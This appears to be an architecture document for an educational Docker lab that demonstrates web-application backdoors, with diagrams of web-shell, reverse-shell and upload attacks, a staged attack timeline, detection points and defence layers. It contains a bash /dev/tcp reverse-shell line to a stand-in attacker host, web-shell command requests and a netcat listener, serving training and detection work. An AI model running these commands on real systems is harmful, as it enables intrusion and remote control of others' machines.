# Backdoor Demo Architecture

## System Overview

```
┌─────────────────────────────────────────────────────────────────┐
│                    Host Machine (Your Computer)                  │
│                                                                   │
│  ┌────────────────────────────────────────────────────────────┐ │
│  │              Docker Network: 172.20.0.0/16                 │ │
│  │                                                            │ │
│  │  ┌──────────────┐      ┌──────────────┐    ┌───────────┐│ │
│  │  │   Victim     │      │   Attacker   │    │ Monitoring││ │
│  │  │   Web App    │      │    Tools     │    │  Dashboard││ │
│  │  │              │      │              │    │           ││ │
│  │  │ 172.20.0.10  │◄────►│ 172.20.0.20  │◄──►│172.20.0.30││ │
│  │  │   :80        │      │              │    │  :9090    ││ │
│  │  └──────────────┘      └──────────────┘    └───────────┘│ │
│  │         │                                        │        │ │
│  │         │                                        │        │ │
│  └─────────┼────────────────────────────────────────┼────────┘ │
│            │                                        │          │
│            │ Port Forward                  Port Forward        │
│            ▼                                        ▼          │
│        localhost:8080                         localhost:9090   │
└─────────────────────────────────────────────────────────────────┘
```

## Component Details

### 1. Victim Web Application (172.20.0.10)

**Container:** `backdoor-victim`
**Base Image:** PHP 8.1 Apache
**Exposed Port:** 8080 → 80

**Components:**
```
/var/www/html/
├── index.php              # Main application
├── upload.php             # Vulnerable file upload
├── admin.php              # Weak authentication
├── .backdoor.php          # Hidden web shell
├── reverse-shell-trigger.php  # Reverse shell backdoor
└── uploads/               # User-uploaded files
```

**Vulnerabilities:**
- No file upload validation
- Hidden backdoor files
- Weak authentication (hardcoded credentials)
- Command injection
- Path traversal
- No input sanitization

### 2. Attacker Tools (172.20.0.20)

**Container:** `backdoor-attacker`
**Base Image:** Kali Linux
**Purpose:** Exploitation and penetration testing

**Components:**
```
/attacks/
├── menu.sh                # Interactive attack menu
├── exploits/
│   ├── 01_webshell_attack.sh
│   ├── 02_reverse_shell.sh
│   ├── 03_file_upload.sh
│   ├── 04_bruteforce.sh
│   ├── 05_persistence.sh
│   ├── 06_exfiltration.sh
│   └── 07_privesc_check.sh
├── payloads/
│   └── reverse_shells.txt
└── tools/
    └── dirb_simple.py
```

**Installed Tools:**
- netcat, nmap, curl, wget
- Python 3 with pwntools, requests
- Nikto, SQLMap, Hydra

### 3. Monitoring Dashboard (172.20.0.30)

**Container:** `backdoor-monitoring`
**Base Image:** Python 3.11
**Exposed Port:** 9090

**Components:**
```
/monitoring/
├── dashboards/
│   └── monitor_dashboard.py   # Flask web dashboard
└── scripts/
    ├── packet_capture.py       # Network traffic analysis
    └── log_analyzer.py         # Log file analysis
```

**Features:**
- Real-time network monitoring
- Suspicious activity detection
- HTTP request logging
- Alert generation
- Visual dashboard

## Attack Flow Diagrams

### Web Shell Attack Flow

```
┌──────────────┐
│   Attacker   │
└──────┬───────┘
       │ 1. HTTP GET Request
       │    /.backdoor.php?cmd=whoami
       ▼
┌──────────────────┐
│  Victim Web App  │
│                  │
│  .backdoor.php   │◄─── Hidden web shell file
│                  │
│  ┌────────────┐  │
│  │PHP Handler │  │
│  └─────┬──────┘  │
│        │         │
│        │ 2. Execute system() function
│        ▼         │
│  ┌────────────┐  │
│  │  OS Shell  │  │
│  └─────┬──────┘  │
│        │         │
│        │ 3. Command Output
│        ▼         │
└─────────┬────────┘
          │ 4. HTTP Response
          │    with command output
          ▼
     ┌──────────────┐
     │   Attacker   │
     └──────────────┘
```

### Reverse Shell Attack Flow

```
Step 1: Attacker sets up listener
┌──────────────┐
│   Attacker   │
└──────┬───────┘
       │
       │ nc -lvp 4444
       │
       ▼
┌──────────────┐
│   Listening  │  ◄─── Port 4444 open
│   on :4444   │
└──────────────┘

Step 2: Trigger reverse shell on victim
┌──────────────┐
│   Attacker   │
└──────┬───────┘
       │
       │ HTTP Request to trigger
       │ /reverse-shell-trigger.php
       ▼
┌──────────────────┐
│  Victim Web App  │
└──────┬───────────┘
       │
       │ Execute: bash -i >& /dev/tcp/attacker/4444 0>&1
       │
       ▼

Step 3: Victim connects back to attacker
┌──────────────┐         ┌──────────────────┐
│   Attacker   │ ◄───────┤  Victim Web App  │
│   :4444      │  CONNECT│     (Shell)      │
└──────────────┘         └──────────────────┘
       │
       │ Interactive shell session
       │ Commands ────────►
       │          ◄──────── Output
       │
```

### File Upload Attack Flow

```
┌──────────────┐
│   Attacker   │
└──────┬───────┘
       │
       │ 1. Upload malicious PHP file
       │    (shell.php with web shell code)
       ▼
┌──────────────────┐
│  upload.php      │
│                  │
│  ┌────────────┐  │
│  │ No validation!
│  │ Saves to   │  │
│  │ uploads/   │  │
│  └─────┬──────┘  │
└────────┼─────────┘
         │
         │ 2. File saved to web-accessible directory
         ▼
┌──────────────────┐
│ /uploads/        │
│   shell.php      │ ◄─── Executable PHP file!
└──────────────────┘
         │
         │ 3. Access uploaded shell
         ▼
┌──────────────┐
│   Attacker   │
└──────┬───────┘
       │
       │ GET /uploads/shell.php?cmd=id
       │
       │ ◄──── Command execution!
```

## Network Communication Patterns

### Normal Traffic
```
Browser ──────► Victim Web App ──────► Database
         HTTP           ▲                (if any)
         :8080          │
                        │ No outbound connections
                        │ (normal behavior)
```

### Backdoor Traffic Patterns

#### Web Shell
```
Attacker ──────► Victim Web App
         HTTP    /.backdoor.php?cmd=...
         :8080          │
                        │ Commands executed
                        │ locally
```

#### Reverse Shell
```
Attacker                Victim Web App
  :4444  ◄──────────────    (initiates)
         TCP             Outbound connection
         ESTABLISHED     to attacker!
                         (SUSPICIOUS!)
```

#### Data Exfiltration
```
Victim Web App ──────────► Attacker Server
               HTTP POST  (or DNS, ICMP)
               Large data transfer
               (SUSPICIOUS!)
```

## Detection Points

### 1. Web Server Level
```
┌─────────────────────┐
│  Apache/Nginx       │
│                     │
│  ┌───────────────┐  │
│  │ Access Logs   │  │◄─── Monitor for:
│  │               │  │     • Suspicious URLs
│  │ /.backdoor    │  │     • Command parameters
│  │ ?cmd=         │  │     • Unusual POST data
│  └───────────────┘  │
└─────────────────────┘
```

### 2. Network Level
```
┌─────────────────────┐
│  Firewall/IDS       │
│                     │
│  Monitor for:       │
│  • Outbound :4444   │◄─── Common backdoor ports
│  • Unusual DNS      │◄─── DNS tunneling
│  • Large uploads    │◄─── Data exfiltration
│  • Shell processes  │◄─── Process analysis
└─────────────────────┘
```

### 3. File System Level
```
┌─────────────────────┐
│  File Integrity     │
│  Monitoring         │
│                     │
│  Check for:         │
│  • New .php files   │◄─── Web shells
│  • Modified binaries│◄─── Trojanized tools
│  • Hidden files     │◄─── .backdoor.php
│  • SUID changes     │◄─── Privilege escalation
└─────────────────────┘
```

### 4. Process Level
```
┌─────────────────────┐
│  Process Monitor    │
│                     │
│  Detect:            │
│  • www-data + bash  │◄─── Web shell
│  • Unusual parents  │◄─── Process injection
│  • Network + shell  │◄─── Reverse shell
│  • /dev/tcp usage   │◄─── Bash TCP
└─────────────────────┘
```

## Security Layers (Defense in Depth)

```
┌───────────────────────────────────────────────────────────┐
│ Layer 7: User Awareness & Training                        │
├───────────────────────────────────────────────────────────┤
│ Layer 6: Application Security                             │
│          • Input validation                               │
│          • Authentication                                 │
│          • Output encoding                                │
├───────────────────────────────────────────────────────────┤
│ Layer 5: Web Application Firewall (WAF)                  │
│          • SQL injection detection                        │
│          • XSS prevention                                 │
│          • Rate limiting                                  │
├───────────────────────────────────────────────────────────┤
│ Layer 4: Intrusion Detection System (IDS)                │
│          • Network traffic analysis                       │
│          • Signature detection                            │
│          • Anomaly detection                              │
├───────────────────────────────────────────────────────────┤
│ Layer 3: Network Segmentation                            │
│          • DMZ isolation                                  │
│          • Firewall rules                                 │
│          • VLANs                                          │
├───────────────────────────────────────────────────────────┤
│ Layer 2: Operating System Hardening                      │
│          • Minimal services                               │
│          • SELinux/AppArmor                              │
│          • Regular updates                                │
├───────────────────────────────────────────────────────────┤
│ Layer 1: Physical Security                               │
│          • Access controls                                │
│          • Secure boot                                    │
│          • Disk encryption                                │
└───────────────────────────────────────────────────────────┘
```

## Data Flow

### Upload Attack Data Flow
```
┌─────────┐    ①    ┌──────────┐    ②    ┌──────────┐
│ Browser │────────►│ upload   │────────►│ uploads/ │
│         │ POST    │  .php    │  save   │ folder   │
└─────────┘  file   └──────────┘         └──────────┘
                                               │
                    ┌──────────────────────────┘
                    │ ③
                    ▼
              ┌──────────┐
              │ shell.php│◄──────── ④ ───────┐
              │ executed │         Access     │
              └──────────┘                ┌───┴───┐
                    │                     │Attacker│
                    │ ⑤                   └───────┘
                    ▼
              ┌──────────┐
              │ Command  │
              │ execution│
              └──────────┘
```

## Timeline of Attack

```
T+0:00  │ Reconnaissance
        │ • Port scanning
        │ • Directory enumeration
        │ • Technology fingerprinting
        │
T+0:05  │ Initial Access
        │ • Upload web shell
        │ • Access hidden backdoor
        │ • Brute force admin panel
        │
T+0:10  │ Execution
        │ • Run commands via web shell
        │ • Enumerate system
        │ • Find sensitive data
        │
T+0:15  │ Persistence
        │ • Add cron job
        │ • Inject SSH key
        │ • Create SUID binary
        │ • Deploy backup shells
        │
T+0:20  │ Privilege Escalation
        │ • Exploit SUID binary
        │ • Kernel exploit
        │ • Sudo misconfiguration
        │
T+0:25  │ Lateral Movement
        │ • Scan internal network
        │ • Compromise other systems
        │ • Pivot through network
        │
T+0:30  │ Exfiltration
        │ • Download sensitive files
        │ • Database dumps
        │ • Credentials
        │
T+0:35  │ Cleanup (or maintain access)
        │ • Clear logs
        │ • Hide files
        │ • Maintain backdoors
```

## Educational Value

This architecture demonstrates:

1. **Attack Techniques**: Real-world backdoor methods
2. **Detection Methods**: How to find and identify backdoors
3. **Defense Strategies**: Multi-layered security approach
4. **Forensic Analysis**: Investigation techniques
5. **Incident Response**: How to respond to breaches

---

**Remember**: This is for educational purposes. Always practice ethical hacking and only on authorized systems.

